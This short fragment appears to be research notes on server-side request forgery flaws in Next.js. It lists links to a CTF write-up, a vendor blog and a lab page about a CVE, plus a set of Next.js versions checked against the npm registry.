- https://www.intigriti.com/researchers/blog/hacking-tools/catflix-ctf-ssrf-nextjs-middleware
- https://www.sonicwall.com/blog/next-js-websocket-upgrade-handler-ssrf
- https://securelayer7.net/lab/cve-2026-64645-nextjs-ssrf-rewrite-destination-hostname (payload doubtful, see E)

Versions: https://registry.npmjs.org/next (exists / dates / engines checked for 14.1.0, 14.2.30, 14.2.31, 14.2.35, 15.5.15, 15.5.20, 15.5.29, 16.2.4, 16.2.10, 16.3.7, 16.4.5).
